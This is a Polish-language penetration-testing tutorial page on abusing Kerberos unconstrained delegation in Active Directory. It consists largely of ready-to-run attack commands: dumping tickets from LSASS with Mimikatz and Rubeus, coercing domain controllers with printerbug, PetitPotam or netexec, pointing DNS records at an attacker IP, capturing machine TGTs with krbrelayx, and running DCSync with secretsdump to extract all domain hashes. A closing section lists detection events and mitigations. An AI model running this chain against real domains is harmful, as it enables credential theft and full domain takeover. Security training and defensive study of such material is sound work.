# <span class="translation-source-anchor" id="unconstrained-delegation"></span>Delegowanie bez ograniczeń

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="unconstrained-delegation-1"></span>Delegowanie bez ograniczeń

To funkcja, którą administrator domeny może włączyć dla dowolnego **komputera** w domenie. Następnie za każdym razem, gdy **użytkownik loguje się** na komputerze, **kopia biletu TGT** tego użytkownika zostanie **wysłana w bilecie TGS** dostarczonym przez kontroler domeny **i zapisana w pamięci procesu LSASS**. Jeśli więc masz uprawnienia administratora na tej maszynie, będziesz w stanie **zrzucić bilety i podszyć się pod użytkowników** na dowolnej maszynie.

Jeśli więc administrator domeny zaloguje się na komputerze z włączoną funkcją „Delegowanie bez ograniczeń”, a Ty masz lokalne uprawnienia administratora na tej maszynie, będziesz w stanie zrzucić bilet i podszyć się pod administratora domeny w dowolnym miejscu (eskalacja uprawnień w domenie).

Możesz **znaleźć obiekty komputerów z tym atrybutem** , sprawdzając, czy atrybut [userAccountControl](<https://msdn.microsoft.com/en-us/library/ms680832(v=vs.85).aspx>) zawiera [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>). Możesz to zrobić za pomocą filtra LDAP „(userAccountControl:1.2.840.113556.1.4.803:=524288)”, którego używa powerview:

```bash
# List unconstrained computers
## Powerview
## A DCs always appear and might be useful to attack a DC from another compromised DC from a different domain (coercing the other DC to authenticate to it)
Get-DomainComputer –Unconstrained –Properties name
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)'

## ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))" --attributes samaccountname,dnshostname,operatingsystem

# Export tickets with Mimikatz
## Access LSASS memory
privilege::debug
sekurlsa::tickets /export #Recommended way
kerberos::list /export #Another way

# Monitor logins and export new tickets
## Doens't access LSASS memory directly, but uses Windows APIs
Rubeus.exe dump
Rubeus.exe monitor /interval:10 [/filteruser:<username>] #Check every 10s for new TGTs
```

Załaduj bilet administratora (lub użytkownika będącego celem ataku) do pamięci za pomocą **Mimikatz** lub **Rubeus, aby wykonać** [**Pass the Ticket**](pass-the-ticket.md).\
Więcej informacji: [https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)<sup>[[2]](#references)</sup>\
[**Więcej informacji o delegowaniu bez ograniczeń na ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="force-authentication"></span>**Wymuszenie uwierzytelnienia**

Jeśli atakujący zdoła **przejąć kontrolę nad komputerem, na którym włączono „Delegowanie bez ograniczeń”**, może **nakłonić** **serwer wydruku** do **automatycznego zalogowania się** na tym komputerze, **zapisując bilet TGT** w pamięci serwera.\
Następnie atakujący może przeprowadzić **atak Pass the Ticket, aby podszyć się pod** konto komputera serwera wydruku użytkownika.

Aby skłonić serwer wydruku do zalogowania się na dowolnym komputerze, możesz użyć narzędzia [**SpoolSample**](https://github.com/leechristensen/SpoolSample):

```bash
.\SpoolSample.exe <printmachine> <unconstrinedmachine>
```

Jeśli bilet TGT pochodzi z kontrolera domeny, możesz przeprowadzić [**atak DCSync**](acl-persistence-abuse/index.html#dcsync) i uzyskać wszystkie hashe z kontrolera domeny.\
[**Więcej informacji o tym ataku na ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)<sup>[[10]](#references)</sup>

Tutaj znajdziesz inne sposoby na **wymuszenie uwierzytelnienia:**


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

Zadziała też każda inna metoda wymuszenia uwierzytelnienia, która sprawi, że ofiara uwierzytelni się za pomocą **Kerberos** na hoście z delegowaniem bez ograniczeń. We współczesnych środowiskach często oznacza to zastąpienie klasycznego scenariusza PrinterBug narzędziami **PetitPotam**, **DFSCoerce**, **ShadowCoerce**, **MS-EVEN** lub metodą wymuszania uwierzytelnienia opartą na **WebClient/WebDAV** — zależnie od tego, który interfejs RPC jest osiągalny.

### <span class="translation-source-anchor" id="abusing-a-userservice-account-with-unconstrained-delegation"></span>Nadużywanie konta użytkownika/usługi z delegowaniem bez ograniczeń

Delegowanie bez ograniczeń **nie dotyczy wyłącznie obiektów komputerów**. Konto **użytkownika/usługi** również można skonfigurować z flagą `TRUSTED_FOR_DELEGATION`. W takim przypadku w praktyce konto musi otrzymywać bilety usługi Kerberos dla **identyfikatora SPN, którego jest właścicielem**.

Prowadzi to do dwóch bardzo częstych ścieżek ataku:

1. Przejmujesz hasło/hash konta **użytkownika** z delegowaniem nieograniczonym, a następnie **dodajesz SPN** do tego samego konta.
2. Konto ma już co najmniej jeden SPN, ale jeden z nich wskazuje na **nieaktualną/wycofaną nazwę hosta**; odtworzenie brakującego **rekordu DNS A** wystarczy, aby przejąć przepływ uwierzytelniania bez modyfikowania zestawu SPN.<sup>[[8]](#references)</sup>

Minimalny przebieg działań w systemie Linux:

```bash
# 1) Find unconstrained-delegation users and their SPNs
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)' -Properties serviceprincipalname | ? {$_.serviceprincipalname}
findDelegation.py -target-domain <DOMAIN_FQDN> <DOMAIN>/<USER>:'<PASS>'

# 2) If needed, add a listener SPN to the compromised unconstrained user
python3 addspn.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -s 'HOST/kud-listener.<DOMAIN_FQDN>' --target-type samname <DC_IP>

# 3) Make the hostname resolve to your attacker box
python3 dnstool.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -r 'kud-listener.<DOMAIN_FQDN>' -a add -t A -d <ATTACKER_IP> <DC_IP>

# 4) Start krbrelayx with the unconstrained user's Kerberos material
#    For user accounts, the salt is usually UPPERCASE_REALM + samAccountName
python3 krbrelayx.py --krbsalt '<DOMAIN_FQDN_UPPERCASE>svc_kud' --krbpass '<PASS>' -dc-ip <DC_IP>

# 5) Coerce the DC/target server to authenticate to the SPN you own
python3 printerbug.py '<DOMAIN>/svc_kud:<PASS>'@<DC_FQDN> kud-listener.<DOMAIN_FQDN>
# Or swap the coercion primitive for PetitPotam / DFSCoerce / Coercer if needed

# 6) Reuse the captured ccache for DCSync or lateral movement
KRB5CCNAME=DC1\\$@<DOMAIN_FQDN>_krbtgt@<DOMAIN_FQDN>.ccache \
  secretsdump.py -k -no-pass -just-dc <DOMAIN_FQDN>/ -dc-ip <DC_IP>
```

Notes:

- Jest to szczególnie przydatne, gdy podmiot z delegowaniem nieograniczonym jest **kontem usługi** , a masz tylko jego poświadczenia, bez możliwości wykonywania kodu na hoście dołączonym do domeny.
- Jeśli użytkownik docelowy ma już **nieaktualny SPN**, odtworzenie odpowiadającego mu **rekordu DNS** może wzbudzić mniej podejrzeń niż dodanie nowego SPN w AD.
- Najnowsze techniki skoncentrowane na systemie Linux wykorzystują `addspn.py`, `dnstool.py`, `krbrelayx.py` oraz jeden mechanizm wymuszania uwierzytelnienia; do przeprowadzenia całego łańcucha nie trzeba uzyskiwać dostępu do hosta z systemem Windows.

### <span class="translation-source-anchor" id="abusing-unconstrained-delegation-with-an-attacker-created-computer"></span>Nadużycie delegowania nieograniczonego z użyciem komputera utworzonego przez atakującego

W nowoczesnych domenach często włączony jest `MachineAccountQuota > 0` (domyślnie 10), co pozwala dowolnemu uwierzytelnionemu podmiotowi utworzyć maksymalnie N obiektów komputerów. Jeśli masz również uprawnienie tokenu `SeEnableDelegationPrivilege` (lub równoważne uprawnienia), możesz skonfigurować nowo utworzony komputer jako zaufany do delegowania nieograniczonego i przechwytywać przychodzące TGT z systemów o podwyższonych uprawnieniach.<sup>[[1]](#references)</sup>

Ogólny przebieg:

1) Utwórz komputer, nad którym masz kontrolę

```bash
# Impacket addcomputer.py (any authenticated user if MachineAccountQuota > 0)
addcomputer.py -computer-name <FAKEHOST> -computer-pass '<Strong.Passw0rd>' -dc-ip <DC_IP> <DOMAIN>/<USER>:'<PASS>'
```

2) Spraw, aby fałszywa nazwa hosta była rozpoznawana w domenie

```bash
# krbrelayx dnstool.py - add an A record for the host FQDN to point to your listener IP
python3 dnstool.py -u '<DOMAIN>\\<FAKEHOST>$' -p '<Strong.Passw0rd>' \
  --action add --record <FAKEHOST>.<DOMAIN_FQDN> --type A --data <ATTACKER_IP> \
  -dns-ip <DC_IP> <DC_FQDN>
```

3) Włącz delegowanie nieograniczone na komputerze kontrolowanym przez atakującego

```bash
# Requires SeEnableDelegationPrivilege (commonly held by domain admins or delegated admins)
# BloodyAD example
bloodyAD -d <DOMAIN_FQDN> -u <USER> -p '<PASS>' --host <DC_FQDN> add uac '<FAKEHOST>$' -f TRUSTED_FOR_DELEGATION
```

Dlaczego to działa: przy delegowaniu nieograniczonym LSA komputera z włączonym delegowaniem buforuje przychodzące TGT. Jeśli nakłonisz kontroler domeny lub serwer z podwyższonymi uprawnieniami do uwierzytelnienia się na fałszywym hoście, jego maszynowy TGT zostanie zapisany i będzie można go wyeksportować.

4) Uruchom krbrelayx w trybie eksportu i przygotuj materiał Kerberos

```bash
# Older labs often use RC4/NT hashes, but modern domains frequently negotiate AES for machine accounts.
# Prefer supplying the AES key directly, or derive it from the known password+salt if needed.
python3 krbrelayx.py --aesKey <AES256_KEY> -dc-ip <DC_IP>

# Alternative if you know the password and correct Kerberos salt:
python3 krbrelayx.py --krbpass '<Strong.Passw0rd>' --krbsalt '<CASE_SENSITIVE_SALT>' -dc-ip <DC_IP>
```

5) Wymuś uwierzytelnienie kontrolera domeny/serwerów na fałszywym hoście

```bash
# netexec (CME fork) coerce_plus module supports multiple coercion vectors
# Common options: METHOD=PrinterBug|PetitPotam|DFSCoerce|MSEven
netexec smb <DC_FQDN> -u '<FAKEHOST>$' -p '<Strong.Passw0rd>' -M coerce_plus -o LISTENER=<FAKEHOST>.<DOMAIN_FQDN> METHOD=PrinterBug
```

krbrelayx zapisze pliki ccache, gdy uwierzytelni się komputer, na przykład:

```
Got ticket for DC1$@DOMAIN.TLD [krbtgt@DOMAIN.TLD]
Saving ticket in DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache
```

6) Użyj przechwyconego maszynowego TGT kontrolera domeny do wykonania DCSync

```bash
# Create a krb5.conf for the realm (netexec helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# Use the saved ccache to DCSync (netexec helper)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Alternatively with Impacket (Kerberos from ccache)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

Uwagi i wymagania:

- `MachineAccountQuota > 0` umożliwia nieuprzywilejowanym użytkownikom tworzenie obiektów komputerów; w przeciwnym razie potrzebujesz jawnych uprawnień.
- Ustawienie `TRUSTED_FOR_DELEGATION` na komputerze wymaga uprawnienia `SeEnableDelegationPrivilege` (lub uprawnień administratora domeny).
- Upewnij się, że nazwa fałszywego hosta jest rozpoznawana (rekord DNS A), aby kontroler domeny mógł połączyć się z nim za pomocą nazwy FQDN.
- Wymuszenie uwierzytelnienia wymaga działającego wektora (PrinterBug/MS-RPRN, EFSRPC/PetitPotam, DFSCoerce, MS-EVEN itp.). Jeśli to możliwe, wyłącz te mechanizmy na kontrolerach domeny.
- Jeśli konto ofiary ma zaznaczoną opcję **„Konto jest wrażliwe i nie można go delegować”** lub należy do grupy **Użytkownicy chronieni**, przekazany TGT nie zostanie dołączony do biletu usługi, więc ten łańcuch nie pozwoli uzyskać TGT nadającego się do ponownego użycia.<sup>[[9]](#references)</sup>
- Jeśli na kliencie/serwerze uwierzytelniającym włączono **Credential Guard** , system Windows blokuje **nieograniczone delegowanie Kerberos**, co może sprawić, że ścieżki wymuszenia, które w innych okolicznościach byłyby prawidłowe, nie zadziałają z perspektywy operatora.

Pomysły na wykrywanie i wzmacnianie zabezpieczeń:

- Generuj alerty dotyczące zdarzenia 4741 (utworzenie konta komputera) oraz 4742/4738 (zmiana konta komputera/użytkownika), gdy ustawiona jest flaga UAC `TRUSTED_FOR_DELEGATION`.
- Monitoruj nietypowe dodawanie rekordów DNS A w strefie domeny.
- Obserwuj nagłe wzrosty liczby zdarzeń 4768/4769 pochodzących z nieoczekiwanych hostów oraz uwierzytelnień DC na hostach innych niż DC.
- Ogranicz `SeEnableDelegationPrivilege` do minimalnego zestawu kont, tam, gdzie to możliwe, ustaw `MachineAccountQuota=0` i wyłącz usługę Print Spooler na kontrolerach domeny. Wymuś podpisywanie LDAP i powiązanie kanału.

### <span class="translation-source-anchor" id="mitigation"></span>Ograniczanie ryzyka

- Ogranicz logowania DA/Admin do określonych usług
- W przypadku kont uprzywilejowanych ustaw opcję „Konto jest wrażliwe i nie może być delegowane”.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [HTB: Delegate — dane logowania SYSVOL → ukierunkowany Kerberoast → nieograniczone delegowanie → DCSync w celu uzyskania DA](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)
- [2] [harmj0y – S4U2Pwnage](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)
- [3] [ired.team – przejęcie domeny za pomocą nieograniczonego delegowania](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)
- [4] [krbrelayx](https://github.com/dirkjanm/krbrelayx)
- [5] [Impacket addcomputer.py](https://github.com/fortra/impacket)
- [6] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [7] [netexec (fork CME)](https://github.com/Pennyw0rth/NetExec)
- [8] [Praetorian – nieograniczone delegowanie w Active Directory](https://www.praetorian.com/blog/unconstrained-delegation-active-directory/)
- [9] [Microsoft Learn – grupa zabezpieczeń Użytkownicy chronieni](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
- [10] [ired.team – przejęcie domeny za pomocą serwera wydruku DC i delegowania Kerberos](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)

{{#include ../../banners/hacktricks-training.md}}
